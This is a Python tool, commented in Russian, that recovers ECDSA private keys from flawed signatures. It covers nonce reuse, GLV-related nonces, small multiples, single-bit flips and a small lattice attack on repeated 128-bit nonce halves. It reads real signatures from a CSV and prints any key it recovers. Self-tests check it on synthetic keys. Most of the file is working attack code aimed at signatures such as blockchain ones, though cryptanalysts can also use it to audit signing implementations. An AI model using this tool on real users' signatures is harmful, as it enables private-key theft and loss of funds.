#!/usr/bin/env python3
"""
ecdsa_no_lll_attacks.py — Алгебраические O(1)/O(256) атаки на ECDSA без LLL + сверхбыстрая 4x4 атака (H103).

Реализует подтверждённые гипотезы для мгновенного триажа подписей ДО запуска тяжёлой решётки LLL:
  - Повтор nonce (r_i == r_j, включая смену знака s при LOW_S: k_j = ±k_i mod N);
  - GLV-корреляция nonce (H89: k_j = ±λ*k_i или ±λ^2*k_i, детект в O(1) через r_j ≡ β*r_i mod P);
  - Малое кратное отношение nonce (H74: k_j = ±c*k_i на кривой без LLL);
  - Single-Bit Flip / Rowhammer (H79: k_j = k_i ± 2^b через 256 удвоений за миллисекунды);
  - Повтор 128-битной половины с C|w (H103: взлом по 2 подписям в 4x4 LLL);
  - Инверсная проверка R_inv (H123: [q]R_inv == [C^-1]G).
"""

from __future__ import annotations

import argparse
import csv
import math
import secrets
import time
from pathlib import Path
from typing import Dict, List, Optional, Sequence, Tuple

from core import (
    BETA,
    KNOWN_MODULES,
    LAMBDA,
    G,
    N,
    P,
    Point,
    ec_add,
    ec_mul,
    ec_neg,
    lll_reduce,
    parse_pubkey_hex,
)

Signature = Tuple[int, int, int]  # (r, s, z)
LAMBDA2 = (LAMBDA * LAMBDA) % N
BETA2 = (BETA * BETA) % P


def _centered(x: int, mod: int) -> int:
    x %= mod
    return x - mod if x > mod // 2 else x


def _verify_d_pair(
    d_cand: int,
    sig_a: Signature,
    sig_b: Signature,
    pubkey: Optional[Tuple[int, int]] = None,
) -> bool:
    if not (1 <= d_cand < N):
        return False
    if pubkey is not None and ec_mul(d_cand, G) != pubkey:
        return False
    for r, s, z in (sig_a, sig_b):
        k = ((z + r * d_cand) * pow(s, -1, N)) % N
        if k == 0:
            return False
        pt = ec_mul(k, G)
        if pt is None or (pt[0] % N) != r:
            return False
    return True


def _lift_x_point(x: int) -> Optional[Tuple[int, int]]:
    rhs = (pow(x, 3, P) + 7) % P
    y = pow(rhs, (P + 1) // 4, P)
    if (y * y) % P != rhs:
        return None
    return (x % P, y)


def solve_nonce_reuse(
    sigs: Sequence[Signature],
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int, int]]:
    """
    O(m)-детектор и решатель повтора nonce k_j ≡ ±k_i (mod N) (включая BIP-62 LOW_S инверсию).
    Возвращает (d, i, j) или None.
    """
    seen: Dict[int, int] = {}
    for j, (r_j, s_j, z_j) in enumerate(sigs):
        if r_j in seen:
            i = seen[r_j]
            r_i, s_i, z_i = sigs[i]
            if s_i == s_j and z_i == z_j:
                continue
            for sign_s in (1, -1):
                den = (s_i - sign_s * s_j) % N
                if den == 0:
                    continue
                k_i = ((z_i - z_j) * pow(den, -1, N)) % N
                if k_i == 0:
                    continue
                d_cand = ((s_i * k_i - z_i) * pow(r_i, -1, N)) % N
                if _verify_d_pair(d_cand, sigs[i], sigs[j], pubkey=pubkey):
                    return d_cand, i, j
        else:
            seen[r_j] = j
    return None


def solve_glv_related_nonces(
    sigs: Sequence[Signature],
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int, int, int]]:
    """
    O(m)-детектор GLV-корреляции nonce (гипотеза H89): k_j ≡ ±λ*k_i или ±λ^2*k_i (mod N).
    В открытом блокчейне проверяется алгебраическим фильтром r_j ≡ β*r_i или β^2*r_i (mod P).
    Возвращает (d, i, j, lam_used) или None.
    """
    r_index: Dict[int, List[int]] = {}
    for idx, (r, _, _) in enumerate(sigs):
        r_index.setdefault(r, []).append(idx)

    glv_lams = (LAMBDA, (-LAMBDA) % N, LAMBDA2, (-LAMBDA2) % N)
    for i, (r_i, s_i, z_i) in enumerate(sigs):
        for b_mul in (BETA, BETA2):
            target_rx = (b_mul * r_i) % P
            if target_rx not in r_index:
                continue
            s_i_inv = pow(s_i, -1, N)
            t1 = (r_i * s_i_inv) % N
            u1 = (z_i * s_i_inv) % N
            for j in r_index[target_rx]:
                if j == i:
                    continue
                r_j, s_j, z_j = sigs[j]
                s_j_inv = pow(s_j, -1, N)
                t2 = (r_j * s_j_inv) % N
                u2 = (z_j * s_j_inv) % N
                for lam in glv_lams:
                    den = (t2 - lam * t1) % N
                    if den == 0:
                        continue
                    d_cand = ((lam * u1 - u2) * pow(den, -1, N)) % N
                    if _verify_d_pair(d_cand, sigs[i], sigs[j], pubkey=pubkey):
                        return d_cand, i, j, lam
    return None


def solve_known_ratio_nonces(
    sigs: Sequence[Signature],
    max_ratio: int = 500,
    max_anchors: int = 32,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int, int, int]]:
    """
    Поиск малых целочисленных кратностей k_j = ±c * k_i (1 <= c <= max_ratio, гипотеза H74)
    прямым блужданием на кривой без LLL. Возвращает (d, i, j, c_signed) или None.
    """
    r_index: Dict[int, List[int]] = {}
    for idx, (r, _, _) in enumerate(sigs):
        r_index.setdefault(r, []).append(idx)

    limit_i = min(len(sigs), max_anchors)
    for i in range(limit_i):
        r_i, s_i, z_i = sigs[i]
        pt_i = _lift_x_point(r_i)
        if pt_i is None:
            continue
        s_i_inv = pow(s_i, -1, N)
        t1 = (r_i * s_i_inv) % N
        u1 = (z_i * s_i_inv) % N
        cur: Point = ec_add(pt_i, pt_i)
        for c in range(2, max_ratio + 1):
            if cur is not None:
                rx = cur[0] % N
                if rx in r_index:
                    for j in r_index[rx]:
                        if j == i:
                            continue
                        r_j, s_j, z_j = sigs[j]
                        s_j_inv = pow(s_j, -1, N)
                        t2 = (r_j * s_j_inv) % N
                        u2 = (z_j * s_j_inv) % N
                        for c_s in (c, -c):
                            den = (t2 - c_s * t1) % N
                            if den == 0:
                                continue
                            d_cand = ((c_s * u1 - u2) * pow(den, -1, N)) % N
                            if _verify_d_pair(d_cand, sigs[i], sigs[j], pubkey=pubkey):
                                return d_cand, i, j, c_s
            cur = ec_add(cur, pt_i)
    return None


def solve_single_bit_flip_rowhammer(
    sigs: Sequence[Signature],
    pubkey: Optional[Tuple[int, int]] = None,
    max_pairs: int = 120,
) -> Optional[Tuple[int, int, int, int]]:
    """
    Rowhammer / Single-Bit Flip атака на nonce (гипотеза H79): k_j = k_i ± 2^b mod N.
    Использует инкрементальное удвоение базовой точки (256 удвоений на пару, ~2 мс/пара без LLL).
    Возвращает (d, i, j, signed_bit) или None.
    """
    m = len(sigs)
    inv_pairs: List[Tuple[int, int, int, int]] = []
    for r, s, z in sigs:
        si = pow(s, -1, N)
        inv_pairs.append((r, s, (r * si) % N, (z * si) % N))

    checked = 0
    for i in range(m):
        r1, _, t1, u1 = inv_pairs[i]
        for j in range(i + 1, m):
            if checked >= max_pairs:
                return None
            checked += 1
            _, _, t2, u2 = inv_pairs[j]
            dt = (t2 - t1) % N
            if dt == 0:
                continue
            du = (u2 - u1) % N
            inv_dt = pow(dt, -1, N)
            d_base = (-du * inv_dt) % N
            k_base = (t1 * d_base + u1) % N
            k_step = (t1 * inv_dt) % N
            if k_step == 0:
                continue

            P0 = ec_mul(k_base, G)
            cur = ec_mul(k_step, G)
            for b in range(256):
                for sgn in (1, -1):
                    delta_pt = cur if sgn == 1 else ec_neg(cur)
                    R_cand = ec_add(P0, delta_pt)
                    if R_cand is not None and (R_cand[0] % N) == r1:
                        d_cand = (d_base + sgn * (1 << b) * inv_dt) % N
                        if _verify_d_pair(d_cand, sigs[i], sigs[j], pubkey=pubkey):
                            return d_cand, i, j, sgn * b
                cur = ec_add(cur, cur)
    return None


def solve_repeated_128b_half(
    sigs: Sequence[Signature],
    C: int,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Сверхбыстрый 4x4 LLL-решатель для повтора 128-битной половины (гипотеза H103):
      k_i = w_i * (1 + 2^128) mod N, где C | w_i и w_i < 2^128.
    Достаточно ВСЕГО 2 подписей (4x4 LLL)!
    """
    m = len(sigs)
    if m < 2 or math.gcd(C, N) != 1:
        return None
    M128 = 1 + (1 << 128)
    C_eff = (C * M128) % N
    if math.gcd(C_eff, N) != 1:
        return None
    inv_eff = pow(C_eff, -1, N)
    q_bound = max(1, (1 << 128) // C)
    W = max(1, N // q_bound)

    M = [[0] * (m + 2) for _ in range(m + 2)]
    for i, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        M[i][i] = N * W
        M[m][i] = ((r * si * inv_eff) % N) * W
        M[m + 1][i] = _centered(((z * si * inv_eff) % N) - (q_bound // 2), N) * W
    M[m][m] = 1
    M[m + 1][m + 1] = N

    red = lll_reduce(M)
    for row in red:
        cand = abs(row[m]) % N
        for d_try in (cand, (N - cand) % N):
            if _verify_d_pair(d_try, sigs[0], sigs[1], pubkey=pubkey):
                return d_try
    return None


def verify_scalar_inverse_relation(k_inv_pt: Point, q: int, C: int) -> bool:
    """
    Проверка инверсной связки скаляра (гипотеза H123):
    для k = q*C и R_inv = [k^-1]G строго выполняется [q]R_inv == [C^-1 mod N]G.
    """
    if k_inv_pt is None or math.gcd(C, N) != 1:
        return False
    lhs = ec_mul(q, k_inv_pt)
    rhs = ec_mul(pow(C, -1, N), G)
    return lhs == rhs


def _load_csv_signatures(path: Path, limit: Optional[int] = None) -> List[Signature]:
    sigs: List[Signature] = []
    with path.open("r", encoding="utf-8", errors="ignore") as f:
        reader = csv.reader(f)
        for row in reader:
            if not row or len(row) < 3:
                continue
            r_raw = row[0].strip()
            if not r_raw or r_raw.startswith("#"):
                continue
            try:
                r = int(r_raw, 16) % N
                s = int(row[1].strip(), 16) % N
                z = int(row[2].strip(), 16) % N
            except ValueError:
                continue
            if r != 0 and s != 0:
                sigs.append((r, s, z))
                if limit is not None and len(sigs) >= limit:
                    break
    return sigs


def _gen_sig(d: int, k: int) -> Signature:
    pt = ec_mul(k, G)
    assert pt is not None
    r = pt[0] % N
    z = secrets.randbelow(N)
    s = (pow(k, -1, N) * (z + r * d)) % N
    return (r, s, z)


def run_self_test() -> None:
    print("[self-test] Проверка ecdsa_no_lll_attacks...")
    d = secrets.randbelow(N - 1) + 1
    Q = ec_mul(d, G)

    # 1. Nonce reuse (вкл. LOW_S flip k2 = N - k1)
    k_rep = secrets.randbelow(N - 1) + 1
    s1 = _gen_sig(d, k_rep)
    s2 = _gen_sig(d, N - k_rep)
    rand_sig = _gen_sig(d, secrets.randbelow(N - 1) + 1)
    res_rep = solve_nonce_reuse([rand_sig, s1, s2], pubkey=Q)
    assert res_rep is not None and res_rep[0] == d
    print("  [PASS] Nonce reuse (вкл. инверсию k -> N-k): d восстановлен в O(1).")

    # 2. GLV-корреляция nonce (H89)
    k_glv1 = secrets.randbelow(N - 1) + 1
    k_glv2 = (LAMBDA * k_glv1) % N
    res_glv = solve_glv_related_nonces([rand_sig, _gen_sig(d, k_glv1), _gen_sig(d, k_glv2)], pubkey=Q)
    assert res_glv is not None and res_glv[0] == d
    print("  [PASS H89] GLV-корреляция nonce (k2 = LAMBDA*k1): d восстановлен без LLL.")

    # 3. Known-Ratio nonce (H74)
    c_true = 173
    k_r1 = secrets.randbelow(N - 1) + 1
    k_r2 = (c_true * k_r1) % N
    t0 = time.time()
    res_ratio = solve_known_ratio_nonces([_gen_sig(d, k_r1), _gen_sig(d, k_r2)], max_ratio=250, pubkey=Q)
    assert res_ratio is not None and res_ratio[0] == d and abs(res_ratio[3]) == c_true
    print(f"  [PASS H74] Known-Ratio nonce (c={c_true}): d восстановлен за {time.time() - t0:.4f}s без LLL.")

    # 4. Rowhammer Single-Bit Flip (H79)
    bit_pos = secrets.randbelow(250) + 1
    k_rh1 = secrets.randbelow(N - 1) + 1
    k_rh2 = k_rh1 ^ (1 << bit_pos)
    t0 = time.time()
    res_rh = solve_single_bit_flip_rowhammer([_gen_sig(d, k_rh1), _gen_sig(d, k_rh2)], pubkey=None)
    assert res_rh is not None and res_rh[0] == d and abs(res_rh[3]) == bit_pos
    print(f"  [PASS H79] Single-Bit Flip (bit={bit_pos}): d восстановлен за {time.time() - t0:.4f}s (без pubkey и без LLL).")

    # 5. Повтор 128b-половины (H103) по 2 подписям
    C_n1p = int(KNOWN_MODULES["n-1_p5"]["C"])
    M128 = 1 + (1 << 128)
    C_eff = (C_n1p * M128) % N
    q_bound = (1 << 128) // C_n1p
    sigs_128 = [_gen_sig(d, (secrets.randbelow(q_bound - 1) + 1) * C_eff) for _ in range(2)]
    assert solve_repeated_128b_half(sigs_128, C_n1p, pubkey=Q) == d
    print("  [PASS H103] Повтор 128b-половины + C_N1P: d восстановлен за 2 подписи (4x4 LLL).")

    # 6. Инверсная связка R_inv (H123)
    C_n1 = int(KNOWN_MODULES["n+1_smooth"]["C"])
    q_inv = secrets.randbelow(100000) + 1
    k_inv_pt = ec_mul(pow((q_inv * C_n1) % N, -1, N), G)
    assert verify_scalar_inverse_relation(k_inv_pt, q_inv, C_n1)
    print("  [PASS H123] Инверсная связка [q]R_inv == [C^-1]G подтверждена.")

    # 7. Негативный контроль
    independent = [_gen_sig(d, secrets.randbelow(N - 1) + 1) for _ in range(6)]
    assert solve_nonce_reuse(independent, pubkey=Q) is None
    assert solve_glv_related_nonces(independent, pubkey=Q) is None
    assert solve_known_ratio_nonces(independent, max_ratio=30, pubkey=Q) is None
    assert solve_single_bit_flip_rowhammer(independent[:3], pubkey=Q) is None
    print("  [PASS] Негативный контроль (случайные nonce): ложных срабатываний нет.")
    print("[self-test] ALL ZERO-LLL ATTACK TESTS PASSED!")


def main() -> int:
    parser = argparse.ArgumentParser(description="Алгебраические O(1)/O(256) атаки на ECDSA без LLL")
    parser.add_argument("--csv", type=Path, help="Путь к CSV <r,s,z>")
    parser.add_argument("--pubkey", type=str, default=None, help="Сжатый/несжатый pubkey hex")
    parser.add_argument("--limit-sigs", type=int, default=500, help="Максимум подписей из CSV")
    parser.add_argument("--max-ratio", type=int, default=500, help="Предел кратности c для Known-Ratio")
    parser.add_argument("--self-test", action="store_true", help="Запустить самотестирование")
    args = parser.parse_args()

    if args.self_test:
        run_self_test()
        return 0
    if not args.csv:
        parser.error("Укажите --csv или --self-test")

    sigs = _load_csv_signatures(args.csv, limit=args.limit_sigs)
    pub = parse_pubkey_hex(args.pubkey) if args.pubkey else None
    print(f"[ecdsa_no_lll_attacks] Загружено {len(sigs)} подписей из {args.csv.name}")

    for name, fn in (
        ("nonce_reuse", lambda: solve_nonce_reuse(sigs, pubkey=pub)),
        ("glv_related", lambda: solve_glv_related_nonces(sigs, pubkey=pub)),
        ("rowhammer_1bit", lambda: solve_single_bit_flip_rowhammer(sigs, pubkey=pub)),
        ("known_ratio", lambda: solve_known_ratio_nonces(sigs, max_ratio=args.max_ratio, pubkey=pub)),
    ):
        res = fn()
        if res is not None:
            print(f"[SOLVED! {name}] d={hex(res[0])} info={res[1:]}")
            return 0
    print("[done] Быстрые алгебраические уязвимости не найдены.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
